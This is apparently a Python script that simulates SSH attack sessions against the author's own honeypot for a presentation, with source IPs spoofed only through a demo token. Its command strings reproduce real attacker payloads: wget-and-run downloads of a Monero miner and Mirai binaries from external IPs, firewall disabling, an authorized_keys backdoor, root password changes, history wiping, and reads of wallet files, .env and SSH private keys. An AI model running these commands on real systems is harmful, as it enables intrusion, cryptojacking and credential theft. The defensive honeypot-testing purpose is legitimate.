"""Simulador de ataques para probar en local y como respaldo en la presentación.

Lanza sesiones SSH falsas contra TU PROPIO honeypot: bots rápidos con exec, fuerza bruta,
un minero, un bot tipo Mirai con busybox, persistencia y un "humano" lento con PTY.

Para que el mapa muestre países distintos, falsea la IP/país de origen usando una marca en la
versión del cliente SSH. El servidor sólo la acepta si tiene DEMO_MODE=true y el mismo
DEMO_TOKEN. Las sesiones de demo se marcan como tales y NO entran a la lista negra.

Uso:
    python scripts/simulate_attacks.py                       # una oleada contra localhost:2222
    python scripts/simulate_attacks.py --loop --interval 20  # oleadas continuas (modo presentación)
    python scripts/simulate_attacks.py --host 20.1.2.3 --port 22 --token MI_TOKEN
"""
from __future__ import annotations

import argparse
import asyncio
import random
import sys

import asyncssh

# (IP de ejemplo, país, lat, lon) — sólo para la demo; nunca se contacta a estas IPs.
SOURCES = [
    ("61.177.172.140", "CN", 32.06, 118.78), ("218.92.0.112", "CN", 31.23, 121.47),
    ("5.188.62.18", "RU", 59.94, 30.31), ("45.141.84.27", "RU", 55.75, 37.62),
    ("177.54.144.20", "BR", -23.55, -46.63), ("103.152.118.42", "IN", 19.08, 72.88),
    ("14.225.205.98", "VN", 21.03, 105.85), ("211.234.116.12", "KR", 37.57, 126.98),
    ("167.235.19.66", "DE", 50.11, 8.68), ("89.248.165.74", "NL", 52.37, 4.90),
    ("36.89.247.10", "ID", -6.21, 106.85), ("104.248.52.31", "US", 40.79, -74.06),
    ("201.150.22.9", "MX", 19.43, -99.13), ("190.85.13.7", "CO", 4.71, -74.07),
    ("80.94.92.40", "RO", 44.43, 26.10), ("101.36.107.3", "HK", 22.32, 114.17),
]

WEAK = ["123456", "admin", "root", "password", "12345678", "toor", "1234"]
STRONG = ["Xk29!aa", "summer2019", "zaq1@WSX", "Admin@2024", "ubnt", "qwerty123!", "P4ssw0rd!x"]
USERS = ["root", "admin", "ubuntu", "test", "oracle", "user", "deploy", "pi"]

RECON = [
    "uname -a; nproc; cat /proc/cpuinfo | grep name | wc -l",
    "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'",
    "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'",
    "whoami; uptime; w; crontab -l",
    "ls -lh $(which ls); lscpu | grep Model; df -h | head -n 2",
]


class BruteClient(asyncssh.SSHClient):
    """Prueba contraseñas en orden dentro de la misma conexión."""

    def __init__(self, passwords: list[str]) -> None:
        self._pw = iter(passwords)

    def password_auth_requested(self) -> str | None:
        return next(self._pw, None)


async def connect(args: argparse.Namespace, user: str, passwords: list[str]) -> asyncssh.SSHClientConnection:
    ip, cc, lat, lon = random.choice(SOURCES)
    # Coherencia: el honeypot recuerda qué contraseña "funciona" por IP. Cada IP falsa usa siempre la misma.
    if len(passwords) == 1 and passwords[0] in WEAK:
        passwords = [WEAK[sum(map(ord, ip)) % len(WEAK)]]
    lat += random.uniform(-1.5, 1.5)
    lon += random.uniform(-1.5, 1.5)
    version = f"libssh_0.9.6 demo/{args.token}/{ip}/{cc}/{lat:.2f}/{lon:.2f}"
    return await asyncssh.connect(
        args.host, args.port, username=user, known_hosts=None,
        client_factory=lambda: BruteClient(passwords), client_version=version,
        preferred_auth="password", connect_timeout=10,
    )


async def bot_exec(args: argparse.Namespace, commands: list[str]) -> None:
    async with await connect(args, "root", [random.choice(WEAK)]) as conn:
        for cmd in commands:
            await conn.run(cmd, check=False, timeout=15)


async def brute_force(args: argparse.Namespace) -> None:
    pws = random.sample(STRONG, 2)
    try:
        conn = await connect(args, random.choice(USERS), pws)
        conn.close()
    except (asyncssh.PermissionDenied, asyncssh.DisconnectError):
        pass


async def miner(args: argparse.Namespace) -> None:
    await bot_exec(args, [
        "cd /tmp || cd /var/tmp; wget -q http://185.199.10.53/xmrig -O .kworker; "
        "chmod +x .kworker; ./.kworker -o stratum+tcp://pool.supportxmr.com:3333 "
        "-u 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A "
        "-p x --background; iptables -F; ufw disable; history -c",
    ])


async def mirai(args: argparse.Namespace) -> None:
    await bot_exec(args, [
        "enable; system; shell; sh; /bin/busybox ECCHI",
        "cd /tmp || cd /var/run || cd /mnt; /bin/busybox wget http://94.156.8.20/bins/mirai.x86 -O m; "
        "/bin/busybox chmod 777 m; ./m ssh.x86; tftp -g -r mirai.arm7 94.156.8.20; /bin/busybox ECCHI",
    ])


async def persistence(args: argparse.Namespace) -> None:
    await bot_exec(args, [
        'cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0mKX mdrfckr" '
        ">> .ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~",
        "echo 'root:Xp0wn3d2024' | chpasswd; useradd -m -s /bin/bash sysbackup; crontab -l",
    ])


async def crypto_thief(args: argparse.Namespace) -> None:
    """Bot que busca carteras de criptomonedas (y cae en los cebos)."""
    await bot_exec(args, [
        "find / -name '*wallet*' 2>/dev/null; ls -la ~/.secret ~/.bitcoin 2>/dev/null",
        "cat ~/.secret/btc_wallet_backup.txt; cat ~/.secret/exchange_api.txt; cat ~/.ssh/id_rsa | head -3",
    ])


async def human(args: argparse.Namespace) -> None:
    """Un 'humano': PTY interactiva, pausas largas e irregulares, explora y roba credenciales."""
    async with await connect(args, "root", ["root"]) as conn:
        proc = await conn.create_process(term_type="xterm-256color", term_size=(120, 40))

        async def drain() -> None:
            try:
                while await proc.stdout.read(4096):
                    pass
            except Exception:  # noqa: BLE001
                pass

        reader = asyncio.create_task(drain())
        steps = ["whoami", "ls -la", "cat notes.txt", "cd /opt/app", "ls -la",
                 "cat .env", "cat docker-compose.yml", "ps aux | grep node",
                 "cat ~/.bash_history", "history -c", "exit"]
        for cmd in steps:
            await asyncio.sleep(random.uniform(2.0, 5.5) / args.speed)
            proc.stdin.write(cmd + "\n")
        await asyncio.sleep(1)
        proc.close()
        reader.cancel()


async def safe(coro: "asyncio.Future[None] | asyncio.Task[None] | object", name: str) -> None:
    try:
        await coro  # type: ignore[misc]
        print(f"  ✓ {name}")
    except Exception as exc:  # noqa: BLE001
        print(f"  ✗ {name}: {exc.__class__.__name__}: {exc}", file=sys.stderr)


async def wave(args: argparse.Namespace) -> None:
    jobs: list[tuple[str, object]] = []
    for _ in range(4):
        jobs.append(("fuerza bruta", brute_force(args)))
    for _ in range(3):
        jobs.append(("bot de reconocimiento", bot_exec(args, [random.choice(RECON)])))
    jobs += [("minero", miner(args)), ("mirai/busybox", mirai(args)),
             ("persistencia", persistence(args)), ("ladrón de cripto", crypto_thief(args)),
             ("humano con PTY", human(args))]
    random.shuffle(jobs)

    async def delayed(i: int, name: str, coro: object) -> None:
        await asyncio.sleep(i * random.uniform(0.4, 1.4) / args.speed)
        await safe(coro, name)

    await asyncio.gather(*(delayed(i, n, c) for i, (n, c) in enumerate(jobs)))


async def main() -> None:
    p = argparse.ArgumentParser(description="Simulador de ataques para el honeypot (sólo demo)")
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=2222)
    p.add_argument("--token", default="demo", help="Debe coincidir con DEMO_TOKEN del servidor")
    p.add_argument("--loop", action="store_true", help="Oleadas continuas")
    p.add_argument("--interval", type=float, default=20.0, help="Segundos entre oleadas")
    p.add_argument("--speed", type=float, default=1.0, help="Multiplicador de velocidad")
    args = p.parse_args()
    n = 1
    while True:
        print(f"Oleada {n} → {args.host}:{args.port}")
        await wave(args)
        if not args.loop:
            break
        n += 1
        await asyncio.sleep(args.interval)


if __name__ == "__main__":
    # Evita errores de codificación en consolas de Windows (cp1252).
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(encoding="utf-8", errors="replace")
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
